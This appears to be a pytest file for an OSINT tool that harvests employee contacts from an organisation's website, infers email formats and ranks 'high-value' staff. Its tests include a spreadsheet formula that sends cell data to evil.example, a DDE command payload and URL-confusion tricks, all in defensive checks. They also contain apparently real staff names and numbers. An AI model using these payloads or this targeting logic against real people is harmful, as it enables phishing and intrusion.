"""Offline unit tests (no network / API keys needed):  pytest -q"""

import pytest

from openpyxl import load_workbook

from osint import analysis
from osint.export import write_report
from osint.graph import (
    route_after_discover,
    route_after_geocode,
    route_after_resolve,
    validate_input,
)
from osint.models import Employee, TargetCompany
from osint.tools.crawler import (
    OutOfScopeError,
    ScopedFetcher,
    html_to_text,
    in_scope,
    parse_sitemap,
    pick_diverse,
    registered_domain,
    score_url,
    PEOPLE_KEYWORDS,
    DOC_KEYWORDS,
)


# ---------- scope guardrail ----------

def test_registered_domain():
    assert registered_domain("https://www.cs.bradley.edu/x") == "bradley.edu"
    assert registered_domain("https://shop.example.co.uk/") == "example.co.uk"


def test_in_scope():
    assert in_scope("https://www.bradley.edu/a", "bradley.edu")
    assert in_scope("https://bradley.edu/", "bradley.edu")
    assert not in_scope("https://bradley.edu.evil.com/", "bradley.edu")
    assert not in_scope("https://notbradley.edu/", "bradley.edu")
    # parser-differential tricks: browsers send these to evil.com
    assert not in_scope("https://evil.com\\@bradley.edu/", "bradley.edu")
    assert not in_scope("https://user@bradley.edu/", "bradley.edu")
    assert not in_scope("https://bradley.edu@evil.com/", "bradley.edu")
    assert in_scope("https://www.bradley.edu/a?next=x@y", "bradley.edu")       # '@' in the query is fine
    assert not in_scope("mailto:a@bradley.edu", "bradley.edu")


def test_fetcher_blocks_out_of_scope_before_network():
    f = ScopedFetcher("bradley.edu")
    try:
        f.get("https://www.google.com/")
        assert False, "should have raised"
    except OutOfScopeError:
        pass
    assert f.requests_made == 0


# ---------- crawling helpers ----------

def test_html_to_text_strips_nav_and_keeps_mailto():
    html = """<html><body><nav>MENU</nav><main><h1>Jane Doe</h1><p>Professor</p>
              <a href="mailto:jdoe@x.edu">email</a><a href="/staff/">Staff</a></main>
              <footer>FOOTER</footer></body></html>"""
    text, links = html_to_text(html, "https://x.edu/page")
    assert "Jane Doe" in text and "mailto:jdoe@x.edu" in text
    assert "MENU" not in text and "FOOTER" not in text
    assert "https://x.edu/staff/" in links


def test_parse_sitemap_index_and_urlset():
    idx = "<sitemapindex><sitemap><loc>https://x.edu/a.xml</loc></sitemap></sitemapindex>"
    assert parse_sitemap(idx) == (["https://x.edu/a.xml"], [])
    us = "<urlset><url><loc>https://x.edu/p</loc></url></urlset>"
    assert parse_sitemap(us) == ([], ["https://x.edu/p"])


def test_scoring_and_diversity():
    assert score_url("https://x.edu/staff-directory/", PEOPLE_KEYWORDS) > score_url("https://x.edu/news/", PEOPLE_KEYWORDS)
    assert score_url("https://x.edu/hr/employee-handbook.pdf", DOC_KEYWORDS) >= 10
    urls = [(10, f"https://x.edu/faculty-staff/p{i}/") for i in range(10)] + [(5, "https://x.edu/about/leadership/")]
    picked = pick_diverse(urls, 6, per_section=3)
    assert sum("faculty-staff" in u for u in picked) == 3
    assert "https://x.edu/about/leadership/" in picked


# ---------- hallucination guard & email format ----------

def test_verify_contact_drops_invented_values():
    page = "Amy Bacon, Associate Professor. (309) 677-2587 akbacon@bradley.edu"
    assert analysis.verify_contact("akbacon@bradley.edu", "309-677-2587", page) == ("akbacon@bradley.edu", "309-677-2587")
    assert analysis.verify_contact("amy.bacon@bradley.edu", "309-555-0000", page) == (None, None)


def test_infer_email_format():
    pairs = [("Jane Doe", "jdoe@x.com"), ("John Smith", "jsmith@x.com"), ("Ann Lee", "ann.lee@x.com")]
    fmt = analysis.infer_email_format(pairs)
    assert fmt["pattern"] == "flast" and fmt["matches"] == 2 and fmt["tested"] == 3
    assert fmt["domain"] == "x.com"


def test_infer_email_format_with_middle_initial():
    fmt = analysis.infer_email_format([("Amy Bacon", "akbacon@bradley.edu"), ("Dr. Bob Jones", "bqjones@bradley.edu")])
    assert fmt["pattern"] == "fmlast"


def test_infer_email_format_empty():
    assert analysis.infer_email_format([])["pattern"] is None


# ---------- pydantic models ----------

def test_employee_email_validation():
    assert Employee(name="  Jane   Doe ", email="mailto:JDoe@X.com").email == "jdoe@x.com"
    assert Employee(name="Jane Doe", email="not-an-email").email is None
    assert Employee(name="  Jane   Doe ").name == "Jane Doe"
    assert Employee(name="Allison Krone ’18").name == "Allison Krone"


def test_target_website_normalized():
    assert TargetCompany(name="X", website="www.x.com").website == "https://www.x.com"


# ---------- graph guardrails / routing ----------

def test_validate_input_rejects_unauthorized_and_bad_input():
    assert validate_input({"address": "1501 W Bradley Ave", "authorized": False})["status"] == "failed"
    nothing = validate_input({"address": "", "company_name": " ", "website": "", "authorized": True})
    assert nothing["status"] == "failed" and any("at least one" in e for e in nothing["errors"])
    assert validate_input({"address": "abc", "authorized": True})["status"] == "failed"


def test_validate_input_accepts_any_single_field(monkeypatch):
    monkeypatch.setenv("GROQ_API_KEY", "test")
    monkeypatch.setenv("TAVILY_API_KEY", "test")
    assert validate_input({"company_name": "Bradley University", "authorized": True})["status"] == "ok"
    assert validate_input({"address": "1501 W Bradley Ave, Peoria", "authorized": True})["status"] == "ok"
    out = validate_input({"website": "bradley.edu", "authorized": True})
    assert out["status"] == "ok" and out["website"] == "https://bradley.edu"


def test_url_typed_into_address_or_company_becomes_the_website(monkeypatch):
    monkeypatch.setenv("GROQ_API_KEY", "test")
    monkeypatch.setenv("TAVILY_API_KEY", "test")
    out = validate_input({"address": "https://www.bradley.edu", "authorized": True})
    assert out["status"] == "ok" and out["website"] == "https://www.bradley.edu" and out["address"] is None
    out = validate_input({"company_name": "bradley.edu", "authorized": True})
    assert out["website"] == "https://bradley.edu" and out["company_name"] is None
    # ordinary names and addresses with dots are left alone
    out = validate_input({"address": "100 N. Main St., St. Louis", "company_name": "Acme Inc.", "authorized": True})
    assert out["website"] is None and out["company_name"] == "Acme Inc."


def test_routing():
    assert route_after_geocode({"target": {"website": "https://x.com"}}) == "infra_recon"
    assert route_after_geocode({"location": {}, "company_name": None}) == "fail"
    assert route_after_geocode({"location": {"lat": 1}, "address": "1 Main St", "company_name": None}) == "resolve_target"
    assert route_after_geocode({"location": {}, "address": None, "company_name": "Acme"}) == "resolve_target"
    assert route_after_geocode({"location": {}, "address": "1 Main St", "company_name": None}) == "resolve_target"
    assert route_after_geocode({"status": "failed", "website": "https://x.com"}) == "fail"
    assert route_after_resolve({"target": {"website": None}}) == "fail"
    assert route_after_resolve({"target": {"website": "https://x.com"}}) == "infra_recon"
    assert route_after_discover({"people_urls": [], "doc_urls": []}) == "summarize"
    assert route_after_discover({"people_urls": ["a"], "doc_urls": []}) == ["extract_people", "analyze_documents"]


# ---------- excel export ----------

def test_write_report(tmp_path):
    state = {
        "address": "1 Main St", "target": {"name": "X Corp", "website": "https://x.com"}, "scope_domain": "x.com",
        "employees": [{"name": "Jane Doe", "title": "CEO", "department": None, "email": "jdoe@x.com",
                       "phone": None, "location": None, "source_url": "https://x.com/team"}],
        "role_contacts": [], "documents": [], "pages_visited": [], "errors": [],
        "summary": {"executive_summary": "ok", "email_format": "flast", "findings": [
            {"title": "T", "severity": "high", "category": "other", "evidence": "e", "recommendation": "r", "source": "LLM analysis"}]},
    }
    p = write_report(state, tmp_path / "r.xlsx")
    wb = load_workbook(p)
    assert wb.sheetnames == ["Summary", "Findings", "Employees", "Role Contacts", "Org Social Accounts", "Documents", "Crawl Log"]
    assert wb["Findings"]["A2"].value == "HIGH"
    assert wb["Employees"]["A2"].value == "Jane Doe"


# ---------- RAG chunking ----------

def test_chunk_corpus_metadata_and_dedup():
    from osint.rag import chunk_corpus

    corpus = [
        {"url": "https://x.edu/handbook.pdf", "title": "Handbook", "kind": "document", "text": "Policy text. " * 300},
        {"url": "https://x.edu/handbook.pdf", "title": "dup", "kind": "document", "text": "Policy text. " * 300},
        {"url": "https://x.edu/tiny", "title": "tiny", "kind": "page", "text": "too short"},
    ]
    docs = chunk_corpus(corpus)
    assert len(docs) > 1
    assert {d.metadata["source"] for d in docs} == {"https://x.edu/handbook.pdf"}
    assert all(len(d.page_content) <= 1000 for d in docs)
    assert docs[0].metadata["title"] == "Handbook"


# ---------- rate limiting ----------

def test_retry_after_parsing():
    from osint.llm import retry_after_seconds

    assert retry_after_seconds("Please try again in 7.66s. Need more") == 7.66
    assert retry_after_seconds("Please try again in 1m2.5s") == 62.5
    assert retry_after_seconds("Please try again in 450ms") == 0.45
    assert retry_after_seconds("no hint here") == 10.0


def test_token_budget_waits_when_full(monkeypatch):
    from osint import llm

    clock = {"t": 1000.0}
    slept = []
    monkeypatch.setattr(llm.time, "monotonic", lambda: clock["t"])

    def fake_sleep(s):
        slept.append(s)
        clock["t"] += s

    monkeypatch.setattr(llm.cancel, "sleep", fake_sleep)
    b = llm.TokenBudget(1000)
    assert b.acquire(600) == 0
    assert b.acquire(300) == 0           # 900 <= 1000, fits
    waited = b.acquire(300)              # 1200 > 1000 -> must wait for the window to roll
    assert waited > 59 and slept


def test_token_budget_wait_time(monkeypatch):
    from osint import llm

    clock = {"t": 500.0}
    monkeypatch.setattr(llm.time, "monotonic", lambda: clock["t"])
    b = llm.TokenBudget(1000)
    assert b.wait_time(400) == 0
    b.acquire(800)
    clock["t"] += 20
    assert 39 < b.wait_time(400) <= 40      # the 800-token event expires 60 s after it was recorded
    assert b.wait_time(100) == 0


def test_spillover_uses_fallback_when_primary_is_busy(monkeypatch):
    from osint import llm

    calls = []

    class FakeRunnable:
        def __init__(self, model):
            self.model = model

        def invoke(self, prompt):
            calls.append(self.model)
            return {"raw": None, "parsed": TargetCompany(name="X"), "parsing_error": None}

    class FakeChat:
        def __init__(self, model):
            self.model = model

        def with_structured_output(self, *a, **k):
            return FakeRunnable(self.model)

    monkeypatch.setattr(llm, "_chat", lambda model, retries=2: FakeChat(model))
    monkeypatch.setattr(llm, "_budgets", {})
    monkeypatch.setattr(llm, "_exhausted", {})
    primary = llm._budget(llm.SETTINGS.primary_model)
    primary.events.append((llm.time.monotonic(), primary.per_minute))  # primary is full
    assert llm.invoke_structured(TargetCompany, "hello").name == "X"
    assert calls == [llm.SETTINGS.fallback_model]


def test_profile_folders_and_listing_preference():
    from osint.tools.crawler import people_page_score, profile_folders

    names = ["amy-bacon", "rob-prescott", "jane-q-doe", "ye-li", "dan-yee"] * 4
    urls = [f"https://www.x.edu/faculty-staff/{n}{'' if i < 5 else '-' + 'abcdefghijklmnopqrst'[i] * 2}/"
            for i, n in enumerate(names)]
    urls += ["https://www.x.edu/news/2024/05/", "https://www.x.edu/academics/las/staff"]
    folders = profile_folders(urls)
    assert folders == {"www.x.edu/faculty-staff"}
    listing = people_page_score("https://www.x.edu/academics/las/staff", folders)
    profile = people_page_score("https://www.x.edu/faculty-staff/amy-bacon/", folders)
    assert listing > profile == 1


def _fake_groq_error(cls, status, message):
    import httpx

    req = httpx.Request("POST", "https://api.groq.com")
    return cls(message, response=httpx.Response(status, request=req), body=None)


def test_daily_limit_and_bad_tool_call_skip_without_waiting(monkeypatch):
    import groq

    from osint import llm

    calls, sleeps = [], []
    errors = {
        (llm.SETTINGS.primary_model, "function_calling"):
            _fake_groq_error(groq.RateLimitError, 429, "Rate limit reached on tokens per day (TPD): Limit 200000. "
                                                       "Please try again in 6m54s."),
        (llm.SETTINGS.fallback_model, "function_calling"):
            _fake_groq_error(groq.BadRequestError, 400, "Failed to parse tool call arguments as JSON"),
    }

    class FakeChat:
        def __init__(self, model):
            self.model = model

        def with_structured_output(self, schema, method, include_raw):
            model = self.model

            class R:
                def invoke(self, prompt):
                    calls.append((model, method))
                    if (model, method) in errors:
                        raise errors[(model, method)]
                    return {"raw": None, "parsed": TargetCompany(name="ok"), "parsing_error": None}
            return R()

    monkeypatch.setattr(llm, "_chat", lambda model, retries=2: FakeChat(model))
    monkeypatch.setattr(llm, "_budgets", {})
    monkeypatch.setattr(llm, "_exhausted", {})
    monkeypatch.setattr(llm.cancel, "sleep", lambda s: sleeps.append(s))
    assert llm.invoke_structured(TargetCompany, "x").name == "ok"
    assert calls[-1] == (llm.SETTINGS.fallback_model, "json_schema")
    assert sleeps == []                                         # never slept on a daily limit
    assert llm.SETTINGS.primary_model in llm._exhausted
    calls.clear()
    llm.invoke_structured(TargetCompany, "y")                    # exhausted model is skipped entirely
    assert all(m != llm.SETTINGS.primary_model for m, _ in calls)


def test_save_and_load_run_roundtrip(tmp_path):
    from osint.export import list_runs, load_run, save_run

    state = {"target": {"name": "X Corp"}, "employees": [{"name": "Jane Doe"}], "corpus": [{"text": "big"}],
             "report_path": str(tmp_path / "osint_x.xlsx")}
    save_run(state, tmp_path / "osint_x_1.json")
    runs = list_runs(tmp_path)
    assert runs[0]["target"] == "X Corp" and runs[0]["people"] == 1
    loaded = load_run(runs[0]["path"])
    assert "corpus" not in loaded and loaded["employees"][0]["name"] == "Jane Doe"
    # the stored xlsx does not exist: the report is looked for next to the JSON (the UI rebuilds it there)
    assert loaded["report_path"] == str(tmp_path / "osint_x_1.xlsx") and not loaded.get("errors")


def _fake_fetcher(tmp_path, monkeypatch, responder):
    import io

    import requests

    from osint.tools import crawler

    f = crawler.ScopedFetcher("x.edu")
    f.cache = crawler.ResponseCache(tmp_path, 24)
    f._robots["https://www.x.edu"] = None          # no robots restrictions
    monkeypatch.setattr(crawler.SETTINGS.__class__, "request_delay", 0.0, raising=False)
    calls = []

    def get(url, **kw):
        calls.append(url)
        return responder(url, requests, io)

    monkeypatch.setattr(f.session, "get", get)
    return f, calls


def test_response_cache_serves_repeat_requests(tmp_path, monkeypatch):
    def ok(url, requests, io):
        r = requests.Response()
        r.status_code, r.url = 200, url
        r.headers["Content-Type"] = "text/html; charset=utf-8"
        body = io.BytesIO(b"<html><main>Jane Doe jdoe@x.edu</main></html>")

        class Raw:  # mimics urllib3's read(amt, decode_content=...)
            def read(self, n, decode_content=True):
                return body.read(n)
        r.raw = Raw()
        return r

    f, calls = _fake_fetcher(tmp_path, monkeypatch, ok)
    p1 = f.fetch_page("https://www.x.edu/staff")
    p2 = f.fetch_page("https://www.x.edu/staff")
    assert len(calls) == 1 and f.cache.hits == 1
    assert "jdoe@x.edu" in p2.text and p1.text == p2.text


def test_response_cache_remembers_timeouts(tmp_path, monkeypatch):
    from osint.tools.crawler import FetchError
    from osint.tools import crawler

    monkeypatch.setattr(crawler.cancel, "sleep", lambda s: None)
    monkeypatch.setattr(crawler, "FETCH_RETRIES", 0)

    def timeout(url, requests, io):
        raise requests.Timeout("read timed out")

    f, calls = _fake_fetcher(tmp_path, monkeypatch, timeout)
    for _ in range(2):
        try:
            f.get("https://www.x.edu/slow-sitemap.xml")
        except FetchError as e:
            last = str(e)
    assert len(calls) == 1 and "cached failure" in last


def _fake_chat_factory(calls, errors=None):
    errors = errors or {}

    class FakeChat:
        def __init__(self, model):
            self.model = model

        def with_structured_output(self, schema, method, include_raw):
            model = self.model

            class R:
                def invoke(self, prompt):
                    calls.append((model, method))
                    if (model, method) in errors:
                        raise errors[(model, method)]
                    return {"raw": None, "parsed": TargetCompany(name=model), "parsing_error": None}
            return R()
    return FakeChat


def test_reserve_model_used_when_main_models_are_busy(monkeypatch):
    from osint import llm

    calls = []
    monkeypatch.setattr(llm, "_chat", lambda model, retries=2: _fake_chat_factory(calls)(model))
    monkeypatch.setattr(llm, "_budgets", {})
    monkeypatch.setattr(llm, "_exhausted", {})
    monkeypatch.setattr(llm, "RESERVE_MODELS", ["reserve/model"])
    assert llm.invoke_structured(TargetCompany, "a").name == llm.SETTINGS.primary_model   # room: main first
    for m in (llm.SETTINGS.primary_model, llm.SETTINGS.fallback_model):
        b = llm._budget(m)
        b.events.append((llm.time.monotonic(), b.per_minute))                             # both full for ~60 s
    assert llm.invoke_structured(TargetCompany, "b").name == "reserve/model"


def test_reserve_model_is_last_resort_after_failures(monkeypatch):
    import groq

    from osint import llm

    calls = []
    bad = _fake_groq_error(groq.BadRequestError, 400, "Failed to call a function")
    errors = {(llm.SETTINGS.primary_model, "function_calling"): bad,
              (llm.SETTINGS.fallback_model, "function_calling"): bad,
              (llm.SETTINGS.fallback_model, "json_schema"): bad}
    monkeypatch.setattr(llm, "_chat", lambda model, retries=2: _fake_chat_factory(calls, errors)(model))
    monkeypatch.setattr(llm, "_budgets", {})
    monkeypatch.setattr(llm, "_exhausted", {})
    monkeypatch.setattr(llm, "RESERVE_MODELS", ["reserve/model"])
    assert llm.invoke_structured(TargetCompany, "a").name == "reserve/model"
    assert calls[-1] == ("reserve/model", "function_calling") and len(calls) == 4


def test_attribution_rejects_neighbours_phone():
    from osint.analysis import attribute_contacts

    page = ("Faculty Directory. Dr. Jane Smith, Professor of Physics. jsmith@x.edu (309) 677-1234. "
            "John Doe, Office Manager, Registrar, jdoe@x.edu. Admissions Office: admissions@x.edu 309-677-1000")
    names = ["Dr. Jane Smith", "John Doe"]
    assert attribute_contacts("Dr. Jane Smith", "jsmith@x.edu", "(309) 677-1234", page, names) == \
        ("jsmith@x.edu", "(309) 677-1234")
    assert attribute_contacts("John Doe", "jdoe@x.edu", "(309) 677-1234", page, names) == ("jdoe@x.edu", None)
    # an email that matches the person's own name is kept wherever it sits
    assert attribute_contacts("John Doe", "jdoe@x.edu", None, "jdoe@x.edu Jane Smith John Doe", names)[0] == "jdoe@x.edu"
    # a generic mailbox listed under Jane is not John's
    assert attribute_contacts("John Doe", "physics@x.edu", None,
                              "John Doe, Registrar. Jane Smith physics@x.edu", names)[0] is None


def test_attribution_keeps_shared_phone_and_unlocatable_names():
    from osint.analysis import attribute_contacts

    page = "Amy Bacon, Advisor, 309.677.2000. Rob Prescott, Advisor, 309.677.2000."
    names = ["Amy Bacon", "Rob Prescott"]
    assert attribute_contacts("Rob Prescott", None, "(309) 677-2000", page, names)[1] == "(309) 677-2000"
    assert attribute_contacts("Amy Bacon", None, "(309) 677-2000", page, names)[1] == "(309) 677-2000"
    # name not found in text (e.g. rendered differently) -> cannot judge, keep
    assert attribute_contacts("Zed Q", "z@x.edu", None, page, names + ["Zed Q"]) == ("z@x.edu", None)
    # contact before any name (header row) belongs to the first following name
    assert attribute_contacts("Amy Bacon", None, "3096771111", "Call 309-677-1111 Amy Bacon Rob Prescott",
                              names)[1] == "3096771111"


def test_attribution_shared_surname_uses_first_name():
    from osint.analysis import attribute_contacts

    page = ("Kim Lake, Director, (309) 677-1000. Wade Helm, Specialist, (309) 677-2331. "
            "Kirstin Hillenburg Lake, Technical Support Specialist, khillenburg@x.edu (309) 677-2396.")
    names = ["Kim Lake", "Wade Helm", "Kirstin Hillenburg Lake"]
    assert attribute_contacts("Kirstin Hillenburg Lake", "khillenburg@x.edu", "(309) 677-2396", page, names) == \
        ("khillenburg@x.edu", "(309) 677-2396")
    assert attribute_contacts("Kim Lake", None, "(309) 677-2396", page, names)[1] is None


def test_profile_folders_rejects_program_sections_and_dedupes_slashes():
    from osint.tools.crawler import pick_diverse, profile_folders

    programs = ["computer-science", "data-science", "political-science", "social-studies", "religious-studies",
                "art-history", "film-studies", "health-science", "game-design", "music-business",
                "sports-communication", "civil-engineering", "food-science", "family-studies", "public-health",
                "animal-science"]
    urls = [f"https://x.edu/academics/{p}/" for p in programs]
    urls += [f"https://x.edu/academics/{p}/faculty/" for p in programs[:8]]     # sections have sub-pages
    urls += [f"https://x.edu/catalog/{p}" for p in programs]                     # leaves, but repeated words
    assert profile_folders(urls) == set()
    assert pick_diverse([(5, "https://x.edu/about/leadership"), (5, "https://x.edu/about/leadership/")], 5) == \
        ["https://x.edu/about/leadership"]


def _drive(gen, dead):
    out, used = [], None
    while True:
        try:
            url = gen.send(used)
        except StopIteration:
            return out
        out.append(url)
        used = url not in dead


def test_budgeted_backfills_skipped_pages():
    from osint.graph import _budgeted

    assert _drive(_budgeted(["a", "b", "c"], ["d", "e"]), dead=set()) == ["a", "b", "c"]
    assert _drive(_budgeted(["a", "b", "c"], ["d", "e"]), dead={"b"}) == ["a", "b", "c", "d"]
    assert _drive(_budgeted(["a", "b"], ["c"]), dead={"a", "b", "c"}) == ["a", "b", "c"]   # backup runs out
    assert _drive(_budgeted([], ["x"]), dead=set()) == []


def test_extract_people_node_backfills_and_guards(monkeypatch):
    from osint import graph
    from osint.models import Employee, PageExtraction
    from osint.tools.crawler import FetchedPage, FetchError

    pages = {
        "https://x.edu/staff": "Jane Smith, Dean, jsmith@x.edu (309) 677-1234. John Doe, Clerk, jdoe@x.edu.",
        "https://x.edu/team": "Amy Bacon, Advisor, abacon@x.edu",
    }

    class FakeFetcher:
        def fetch_page(self, url):
            if url == "https://x.edu/dead":
                raise FetchError("404")
            real = "https://x.edu/staff" if url == "https://x.edu/staff-redirect" else url
            return FetchedPage(url=real, content_type="html", text=pages[real] + " " * 60, links=[], html="")

    llm_calls = []

    def fake_llm(schema, prompt):
        llm_calls.append(prompt)
        if "Jane Smith" in prompt:   # the LLM wrongly copies Jane's phone onto John
            return PageExtraction(employees=[Employee(name="Jane Smith", email="jsmith@x.edu", phone="(309) 677-1234"),
                                             Employee(name="John Doe", email="jdoe@x.edu", phone="(309) 677-1234")])
        return PageExtraction(employees=[Employee(name="Amy Bacon", email="abacon@x.edu")])

    monkeypatch.setattr(graph, "_fetcher", lambda scope: FakeFetcher())
    monkeypatch.setattr(graph, "invoke_structured", fake_llm)
    out = graph.extract_people({"target": {"name": "X"}, "scope_domain": "x.edu",
                                "people_urls": ["https://x.edu/dead", "https://x.edu/staff"],
                                "people_backup": ["https://x.edu/staff-redirect", "https://x.edu/team"]})
    assert len(llm_calls) == 2                                   # dead link + duplicate replaced from backup
    people = {e["name"]: e for e in out["employees"]}
    assert set(people) == {"Jane Smith", "John Doe", "Amy Bacon"}
    assert people["John Doe"]["phone"] is None and people["Jane Smith"]["phone"] == "(309) 677-1234"
    assert [v["status"] for v in out["pages_visited"]] == ["error", "ok", "skipped (duplicate)", "ok"]


def test_target_category():
    from osint.analysis import target_category as tc

    assert tc("Technical Support Specialist", "Information Technology") == "IT / privileged access"
    assert tc("Help Desk Manager", None) == "IT / privileged access"
    assert tc("Payroll Coordinator", "Human Resources") == "Finance / payments"
    assert tc("Benefits Specialist", "Human Resources") == "HR / personnel data"
    assert tc("Executive Assistant to the President", None) == "Executive support"
    assert tc("Provost and Vice President for Academic Affairs", None) == "Executive"
    assert tc("Professor of Finance", "Finance and Quantitative Methods") is None      # teaching faculty
    assert tc("Professor and Dean", "College of Business") == "Executive"
    assert tc("Admissions Counselor", "Admissions") is None
    assert tc(None, None) is None
    assert tc(None, "Programmer/Analyst") == "IT / privileged access"                  # title in department field
    assert tc("Associate Chair and Lecturer", "Center for Cybersecurity") is None       # academic, not IT ops
    assert tc(None, "Technical Writer; Staff Council President") is None


def test_high_value_finding_counts_reachable_employees_only():
    from osint.analysis import baseline_findings

    people = [{"name": f"P{i}", "title": "Help Desk Technician", "email": f"p{i}@x.edu", "source_url": "u"}
              for i in range(3)]
    people += [{"name": "Trustee T", "title": "Trustee", "affiliation": "affiliate", "email": "t@x.edu",
                "source_url": "u"},
               {"name": "Quiet Q", "title": "Payroll Clerk", "source_url": "u"}]          # no contact info
    f = [x for x in baseline_findings({"employees": people}) if "high-value" in x["title"]]
    assert len(f) == 1 and f[0]["title"].startswith("3 ") and "IT / privileged access: 3" in f[0]["evidence"]


def test_excel_export_neutralises_formula_injection(tmp_path):
    import openpyxl

    from osint.export import write_report

    path = write_report({"target": {"name": '=HYPERLINK("http://evil.example/?"&B5,"click")'},
                         "employees": [{"name": "=1+1", "title": "+cmd|' /C calc'!A0",
                                        "source_url": "https://x.edu/staff"}],
                         "summary": {}, "email_format": {}}, tmp_path / "r.xlsx")
    wb = openpyxl.load_workbook(path)
    cells = [c for ws in wb for row in ws.iter_rows() for c in row]
    assert not [c.coordinate for c in cells if c.data_type == "f"]
    assert any(c.value == "=1+1" for c in cells)                           # text preserved verbatim
    link = next(c for c in wb["Employees"][2] if c.value == "https://x.edu/staff")
    assert link.hyperlink.target == "https://x.edu/staff"


def test_name_headings_and_recall_retry(monkeypatch):
    from osint import graph
    from osint import heuristic as _h
    monkeypatch.setattr(_h, "fill_from_cards", lambda people, html, missing: ([], 0))  # exercise the LLM retry
    from osint.analysis import missed_names, name_headings
    from osint.models import Employee, PageExtraction
    from osint.tools.crawler import FetchedPage

    board = ["Kenneth Adams", "Steve Bergstrom", "Elliott Brink", "Keith Brooks", "Stacy Brooks", "Avery Bushnell"]
    html = ("<h2>Leadership Team</h2><h3>Jacob Young</h3><p>Director</p><h2>Advisory Board</h2>"
            + "".join(f"<h4>{n}</h4><p>Advisor, Acme Corp</p>" for n in board) + "<h3>Strategic Plan</h3>")
    assert name_headings(html) == ["Jacob Young"] + board
    assert missed_names(["Dr. Jacob Young", "Kenneth Adams"], ["Jacob Young"]) == ["Kenneth Adams"]

    calls = []

    def fake_llm(schema, prompt):
        calls.append(prompt)
        if len(calls) == 1:                       # first pass drops the advisory board
            return PageExtraction(employees=[Employee(name="Jacob Young", title="Director")])
        assert "<untrusted_name_list>" in prompt and "Kenneth Adams" in prompt
        return PageExtraction(employees=[Employee(name=n, title="Advisor", affiliation="external") for n in board]
                              + [Employee(name="Jacob Young", title="Director")])

    class F:
        def fetch_page(self, url):
            text = "Jacob Young Director " + " ".join(f"{n} Advisor, Acme Corp" for n in board)
            return FetchedPage(url=url, content_type="html", text=text, links=[], html=html)

    monkeypatch.setattr(graph, "_fetcher", lambda scope: F())
    monkeypatch.setattr(graph, "invoke_structured", fake_llm)
    out = graph.extract_people({"target": {"name": "X"}, "scope_domain": "x.edu", "people_urls": ["https://x.edu/team"]})
    assert len(calls) == 2 and len(out["employees"]) == 7
    assert any(line.startswith("Recall check re-asked") for line in out["log"])


def test_robots_txt_follows_rfc9309(tmp_path, monkeypatch):
    from osint.tools.crawler import FetchError
    from osint.tools import crawler

    monkeypatch.setattr(crawler.cancel, "sleep", lambda s: None)
    monkeypatch.setattr(crawler, "FETCH_RETRIES", 0)

    def robots(status=None, exc=None, body=""):
        def responder(url, requests, io):
            if exc:
                raise exc(requests)
            r = requests.Response()
            r.status_code, r.url, r._content = status, url, body.encode()
            return r
        return responder

    cases = [(robots(503), False), (robots(exc=lambda rq: rq.ConnectionError("reset")), False),
             (robots(404), True), (robots(200, body="User-agent: *\nDisallow: /private/"), True)]
    for responder, allowed in cases:
        f, _ = _fake_fetcher(tmp_path, monkeypatch, responder)
        f._robots.clear()
        assert f.robots_allows("https://www.x.edu/staff") is allowed
    f, _ = _fake_fetcher(tmp_path, monkeypatch, robots(200, body="User-agent: *\nDisallow: /private/"))
    f._robots.clear()
    assert not f.robots_allows("https://www.x.edu/private/hr")
    f, _ = _fake_fetcher(tmp_path, monkeypatch, robots(503))
    f._robots.clear()
    try:
        f.get("https://www.x.edu/staff")
        raise AssertionError("should be blocked")
    except FetchError as e:
        assert "RFC 9309" in str(e)


def test_geocode_cache(tmp_path, monkeypatch):
    import dataclasses

    from osint.models import OrgCandidate
    from osint.tools import geocode as gc

    monkeypatch.setattr(gc, "SETTINGS", dataclasses.replace(gc.SETTINGS, output_dir=tmp_path))
    calls = []

    def fake(address, company):
        calls.append(address)
        return gc.GeocodeResult(lat=1.0, lon=2.0, display_name="X", candidates=[OrgCandidate(name="X U", website="https://x.edu")])

    monkeypatch.setattr(gc, "_geocode_uncached", fake)
    a = gc.geocode_address("1 Main St,  Peoria", "X U")
    b = gc.geocode_address("1 main st, peoria", "x u")          # same key after normalising case/spaces
    assert len(calls) == 1 and b.candidates[0].website == "https://x.edu" and a.lat == b.lat
    gc.geocode_address("1 Main St, Peoria", None)                 # different company -> different entry
    assert len(calls) == 2

    def boom(address, company):
        raise gc.GeocodeError("down")

    monkeypatch.setattr(gc, "_geocode_uncached", boom)
    try:
        gc.geocode_address("2 Other Rd", None)
    except gc.GeocodeError:
        pass
    assert not gc._cache_path("2 Other Rd", None).exists()        # failures are not cached


def test_llm_cache(tmp_path, monkeypatch):
    import dataclasses

    from osint import llm

    monkeypatch.setattr(llm, "SETTINGS", dataclasses.replace(llm.SETTINGS, output_dir=tmp_path))
    monkeypatch.setattr(llm, "CACHE_HOURS", 24)
    monkeypatch.setattr(llm, "_budgets", {})
    monkeypatch.setattr(llm, "_exhausted", {})
    calls = []
    monkeypatch.setattr(llm, "_chat", lambda model, retries=2: _fake_chat_factory(calls)(model))
    first = llm.invoke_structured(TargetCompany, "same prompt")
    again = llm.invoke_structured(TargetCompany, "same prompt")
    other = llm.invoke_structured(TargetCompany, "different prompt")
    assert len(calls) == 2 and first == again and other.name
    assert llm.USAGE.cached >= 1 and "reused from the LLM cache" in llm.USAGE.describe()


def test_exposure_score_is_explainable():
    from osint.analysis import exposure_score
    it = {"name": "Ann Lee", "title": "Director of Information Technology", "email": "alee@x.edu",
          "phone": "309-555-1212", "photo_url": "https://x.edu/a.jpg"}
    score, level, why = exposure_score(it)
    assert (score, level) == (80, "High") and "direct phone" in why and any("high-value" in r for r in why)
    assert exposure_score({"name": "Bo Ng", "email_inferred": "bng@x.edu"})[:2] == (10, "Low")
    assert exposure_score({**it, "social_links": ["a"]}, manages=4)[0] == 100            # capped
    trustee = {**it, "affiliation": "trustee"}                                             # not an employee role
    assert not any("high-value" in r for r in exposure_score(trustee)[2])


@pytest.mark.parametrize("title,expected", [
    ("Student", True), ("Student Worker", True), ("Graduate Assistant", True), ("Graduate Teaching Assistant", True),
    ("PhD Candidate", True), ("Computer Science major in the Class of 2027", True), ("Alumnus, Board Member", True),
    ("Undergraduate Student", True), ("Student Ambassador", True),
    ("Director of Student Affairs", False), ("Student Success Coordinator", False),
    ("Graduate Student Services Coordinator", False), ("Assistant Professor", False),
    ("Senior Systems Engineer", False), ("Associate Director of Alumni Relations", False),
    ("Alumni Relations Associate", False), ("Dean of Students", False), ("", False), (None, False),
])
def test_is_student(title, expected):
    from osint.analysis import is_student
    assert is_student(title) is expected


def test_extract_people_runs_llm_calls_in_parallel_in_crawl_order(monkeypatch):
    import threading
    import time as _time

    from osint import graph
